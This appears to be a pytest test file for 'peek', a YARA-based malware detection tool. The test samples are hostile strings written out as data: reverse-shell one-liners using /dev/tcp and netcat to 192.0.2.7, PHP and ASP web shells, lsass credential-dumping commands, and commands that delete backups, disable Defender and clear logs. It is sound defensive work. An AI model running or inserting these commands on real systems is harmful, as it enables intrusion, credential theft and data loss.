import base64
import re
import time
from importlib import resources
from pathlib import Path

import pytest
import yara_x

from peek import rules
from peek.rules import find_rules, load_rules

README = Path(__file__).parents[1] / "README.md"
SOURCE = resources.files("peek").joinpath("rules.yar").read_text("utf-8")
DOS_TEXT = b"This program cannot be run in DOS mode"
# How nearly every Windows program begins, and the ones from Delphi.
PROGRAM = bytes.fromhex("4d5a9000 03000000 04000000 ffff0000 b8").ljust(78, b"\0") + DOS_TEXT
DELPHI = bytes.fromhex("4d5a5000 02000000 04000f00 ffff0000 b8").ljust(78, b"\0") + DOS_TEXT

# For each rule: files that it must find, and files that look similar but are normal. Together, the
# first ones have every text of the rule, and a test looks for this.
EXAMPLES = {
    "delete_backups": (
        [
            "vssadmin.exe Delete Shadows /all /quiet",
            "wmic shadowcopy delete",
            "wbadmin delete catalog -quiet",
            "wbadmin.exe delete systemstatebackup",
            "wbadmin delete backup",
            "bcdedit /set {default} recoveryenabled No",
        ],
        ["Click here to delete shadows from the picture", "vssadmin list shadows", "wbadmin get"],
    ),
    "disable_defender": (
        [
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            r"SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware",
            r"Add-MpPreference -ExclusionPath C:\Users",
            "net stop WinDefend",
            'sc.exe stop "WinDefend"',
        ],
        ["Get-MpPreference", "sc query windefend", "net stop spooler"],
    ),
    "clear_logs": (
        ["wevtutil cl System", "wevtutil.exe clear-log Security", "Clear-EventLog -LogName System"],
        ["wevtutil qe System", "Get-EventLog", "wevtutil class"],
    ),
    "hidden_powershell": (
        [
            "powershell.exe -nop -w hidden -c 1",
            "PowerShell  -WindowStyle  Hidden",
            "powershell -win hidden",
            "powershell -enc VwByAGkAdABlAC0ASABvAHMAdAA=",
            "powershell -EncodedCommand  VwByAGkAdABlAC0ASABvAHMAdAA=",
            "powershell -e VwByAGkAdABlAC0ASABvAHMAdAA=",
        ],
        [
            "powershell -File setup.ps1",
            "bash -w hidden",  # no PowerShell
            "xpowershel -enc VwByAGkAdABlAC0ASABvAHMAdAA=",
            "powershell -e _OLD_VIRTUAL_PYTHONHOME",  # from the program uv
            "powershell -enc VwByAGkAdABlAC0ASAB",  # one letter too short
            "powershell-windowstyle",
        ],
    ),
    "skip_question": (
        [
            r"Software\Classes\ms-settings\shell\open\command",
            r"Software\\Classes\\mscfile\\shell\\open\\command",  # in the source code of a script
        ],
        [r"Software\Classes\http\shell\open\command"],
    ),
    "sandbox_check": (
        [
            "VBoxGuest.sys VBoxMouse.sys",
            "VBoxService.exe vmtoolsd.exe",
            "vmhgfs.sys vmmouse.sys",
            "SbieDll.dll VBOXGUEST",
            "ollydbg.exe x64dbg.exe procmon.exe",
            "wireshark.exe ProcessHacker.exe fiddler.exe",
        ],
        ["VBoxGuest VBoxGuest", "SbieDll.dll", "wireshark fiddler", "SbieDll ollydbg x64dbg"],
    ),
    "saved_passwords": (
        [
            r"\Google\Chrome\User Data\Default\Login Data SELECT username_value, password_value",
            "logins.json key4.db",
        ],
        ["Login Data", "password_value", "logins.json", "key4.db", "Login Data key4.db"],
    ),
    "dump_passwords": (
        [
            "sekurlsa::logonpasswords",
            r"C:\Windows\Temp\lsass.dmp",
            r"rundll32 comsvcs.dll, MiniDump 624",
            "rundll32 comsvcs.dll,#24 624",
            "rundll32 comsvcs #+24",
            "procdump.exe -accepteula -ma lsass.exe",
        ],
        ["lsass.exe", "comsvcs.dll", "procdump -ma notepad.exe", "MiniDumpWriteDump"],
    ),
    "memory_loader": (
        ["_ReflectiveLoader@4", "Invoke-ReflectivePEInjection"],
        ["ReflectionLoader", "reflectiveloader"],
    ),
    "ransom_note": (
        [
            "All your files have been encrypted! Send 0.1 Bitcoin",
            "Your files are encrypted. Open http://abc.onion",
            "Your files were encrypted. Buy the decryptor",
        ],
        ["Your files are encrypted in our cloud", "We accept Bitcoin", "a decryptor for .onion"],
    ),
    "crypto_miner": (
        [
            "stratum+tcp://pool.example.com:3333",
            "stratum+ssl://%s:%d",
            "stratum2+tcp://$POOL",
            "STRATUM+TLS://[2001:db8::1]:1",
            "stratum1+udp://{0}",
        ],
        ["stratum", "stratum+tcp://", "tcp://pool.example.com"],
    ),
    "chat_key": (
        [
            "https://discord.com/api/webhooks/" + "1" * 18 + "/a",
            "https://discordapp.com/api/webhooks/" + "1" * 17 + "/a",
            "https://api.telegram.org/bot" + "1" * 10 + ":a",
        ],
        [
            "https://discord.com/api/webhooks/{id}/{token}",  # a library
            "https://discord.com/api/webhooks/" + "1" * 16 + "/a",
            "https://api.telegram.org/bot{token}/sendMessage",
        ],
    ),
    "network_shell": (
        [
            "bash -i >& /dev/tcp/192.0.2.7/4444 0>&1",
            "exec 5<>/dev/udp/$HOST/$PORT",
            "nc 192.0.2.7 4444 -e /bin/sh",
            "ncat --ssl -e /bin/bash 192.0.2.7 4444",
        ],
        ["/dev/tcp/host/port", "/dev/tcp/*/*", "nc -l 4444", "nc 192.0.2.7 4444\n -e /bin/sh"],
    ),
    "web_shell": (
        [
            "<?php eval($_POST['a']); ?>",
            "<?php @system( $_GET[1] );",
            "<?php assert(base64_decode($_REQUEST['a']));",
            "<?php passthru(@$_COOKIE['a']);",
            '<% eval request("a") %>',
            '<% Execute(Request.Form("a")) %>',
            '<%eval(Request.Item["a"])%>',
        ],
        [
            "<?php echo $_GET['a']; exec($command);",
            "client.execute(request)",
            'Failed to execute request "a"',
            "eval(requests)",
        ],
    ),
    "upx": (
        ["MZ UPX!", b"\0" * 2048 + b"UPX!"],
        [b"\0" * 2049 + b"UPX!", "UPX"],
    ),
    "encoded_program": (
        [
            bytes(byte ^ 1 for byte in DOS_TEXT),
            bytes(byte ^ 255 for byte in DOS_TEXT),
            base64.b64encode(b"MZ" + DOS_TEXT),
            base64.b64encode(b"MZ." + DOS_TEXT),
            base64.b64encode(b"MZ.." + DOS_TEXT),
            base64.b64encode(DOS_TEXT).decode().encode("utf-16-le"),
            base64.encodebytes(PROGRAM),  # with line breaks
            base64.encodebytes(DELPHI),
            base64.b64encode(PROGRAM[:20]).decode().encode("utf-16-le"),
            base64.b64encode(DELPHI[:20]).decode().encode("utf-16-le"),
        ],
        [PROGRAM, bytes(byte ^ 1 for byte in DOS_TEXT[:30])],
    ),
}
# These rules are for scripts and headers, and there the text is never UTF-16.
ONLY_ASCII = {"web_shell", "upx", "encoded_program"}
# Linux and browsers see a difference between "a" and "A". Windows does not.
CASE_MATTERS = {"saved_passwords", "memory_loader", "network_shell", "upx", "encoded_program"}


def find(data):
    if isinstance(data, str):
        data = data.encode()
    findings, problems = find_rules(data)
    assert problems == []
    return [found.rule for found in findings]


@pytest.mark.parametrize(
    ("rule", "text"), [(rule, text) for rule, (bad, _) in EXAMPLES.items() for text in bad]
)
def test_what_a_rule_must_find(rule, text):
    assert find(text) == [rule]


@pytest.mark.parametrize("text", [text for _, normal in EXAMPLES.values() for text in normal])
def test_what_is_normal(text):
    assert find(text) == []


@pytest.mark.parametrize("rule", [rule for rule in EXAMPLES if rule not in ONLY_ASCII])
def test_windows_texts_are_utf16(rule):
    for text in EXAMPLES[rule][0]:
        assert find(text.encode("utf-16-le")) == [rule]


@pytest.mark.parametrize("rule", [rule for rule in EXAMPLES if rule not in CASE_MATTERS])
def test_windows_ignores_the_case(rule):
    for text in EXAMPLES[rule][0]:
        assert find(text.upper()) == find(text.lower()) == [rule]


def test_every_rule_and_every_text_has_an_example():
    names = re.findall(r"^rule (\w+)", SOURCE, re.M)
    assert names == list(dict.fromkeys(names)) and set(names) == set(EXAMPLES)
    for name, (bad, _) in EXAMPLES.items():
        used, known = set(), set()
        for text in bad:
            data = text.encode() if isinstance(text, str) else text
            (rule,) = yara_x.Scanner(load_rules()).scan(data).matching_rules
            known |= {pattern.identifier for pattern in rule.patterns}
            used |= {pattern.identifier for pattern in rule.patterns if pattern.matches}
        assert used == known, name


def test_every_rule_is_in_the_readme():
    about = r'^rule (\w+) \{\n    meta:\n        description = "(.+)"\n        technique = "(.+)"\n'
    blocks = re.findall(about, SOURCE, re.M)
    assert len(blocks) == len(EXAMPLES)
    readme = README.read_text()
    for name, description, technique in blocks:
        assert re.fullmatch(r"T\d{4}(\.\d{3})?", technique)
        assert f"| `{name}` | {technique} | {description[0].upper()}{description[1:]}" in readme


def test_no_condition_counts():
    # peek stops after the first place of a text. So "#a > 5" is never true, without an error.
    conditions = re.findall(r"    condition:\n(.*?)\n\}", SOURCE, re.S)
    assert len(conditions) == len(EXAMPLES)
    assert not any(re.search(r"[#@!]", condition) for condition in conditions)
    rule = yara_x.compile('rule a { strings: $a = "a" condition: #a > 5 }')
    scanner = yara_x.Scanner(rule)
    assert len(scanner.scan(b"a" * 9).matching_rules) == 1
    scanner.max_matches_per_pattern(1)
    assert len(scanner.scan(b"a" * 9).matching_rules) == 0


def test_no_rule_is_slow():
    compiler = yara_x.Compiler(error_on_slow_pattern=True)
    compiler.add_source(SOURCE)
    assert compiler.warnings() == []


@pytest.mark.parametrize(
    ("data", "evidence"),
    [
        (b"..WMIC ShadowCopy Delete", '"ShadowCopy Delete" at 0x7'),
        (b"..." + "shadowcopy delete".encode("utf-16-le"), '"shadowcopy delete" at 0x3'),
        (
            b"recoveryenabled no, shadowcopy delete, shadowcopy delete",
            '"shadowcopy delete" at 0x14, "recoveryenabled no" at 0x0',  # each text only once
        ),
    ],
)
def test_the_evidence(data, evidence):
    ((found,), _) = find_rules(data)
    assert (found.rule, found.technique) == ("delete_backups", "T1490")
    assert found.evidence == f"commands that delete the backups of Windows: {evidence}"


def test_the_evidence_for_xor_is_readable():
    ((found,), _) = find_rules(b"." * 300 + bytes(byte ^ 0x0A for byte in DOS_TEXT))
    assert found.evidence.endswith(f': "{DOS_TEXT.decode()}" at 0x12c with the XOR key 0x0a')


def test_other_letters_in_the_evidence():
    ((found,), _) = find_rules(b"nc \xe9 -e /bin/sh")
    assert found.evidence.endswith(r': "nc \xe9 -e /bin/sh" at 0x0')


def test_a_long_text_is_cut():
    path = "a" * 60
    ((found,), _) = find_rules(f"/dev/tcp/{path}/80".encode())
    assert found.evidence.endswith(': "/dev/tcp/' + "a" * 51 + '" at 0x0')


def test_a_file_full_of_matches_is_fast():
    # Without the limit, there would be a million matches for each text.
    data = b"shadowcopy delete recoveryenabled no " * 1_000_000
    start = time.monotonic()
    ((found,), problems) = find_rules(data)
    assert problems == [] and len(found.evidence) < 120
    assert time.monotonic() - start < 10


def test_a_search_that_does_not_end_is_a_problem(monkeypatch):
    slow = "rule a { condition: for all i in (0..100000000000) : (uint8(i % 9) == 0) }"
    monkeypatch.setattr(rules, "load_rules", lambda: yara_x.compile(slow))
    monkeypatch.setattr(rules, "TIMEOUT", 1)
    findings, problems = find_rules(bytes(9))
    assert findings == []
    assert problems == ["the search with the YARA rules did not finish: timeout"]


def test_an_error_in_the_search_is_a_problem(monkeypatch):
    class Broken:
        def __init__(self, _):
            self.set_timeout = self.max_matches_per_pattern = lambda _: None

        def scan(self, _):
            raise yara_x.ScanError("no memory")

    monkeypatch.setattr(yara_x, "Scanner", Broken)
    problem = "the search with the YARA rules did not finish: no memory"
    assert find_rules(b"") == ([], [problem])


def test_an_error_in_the_rules_ends_the_program(monkeypatch, tmp_path):
    # A report without the rules would look harmless.
    (tmp_path / "rules.yar").write_text("rule a { condition: $a }")
    monkeypatch.setattr(resources, "files", lambda _: tmp_path)
    load_rules.cache_clear()
    with pytest.raises(yara_x.CompileError):
        find_rules(b"")
    (tmp_path / "rules.yar").unlink()
    with pytest.raises(FileNotFoundError):
        find_rules(b"")


def test_the_empty_file():
    assert find(b"") == []
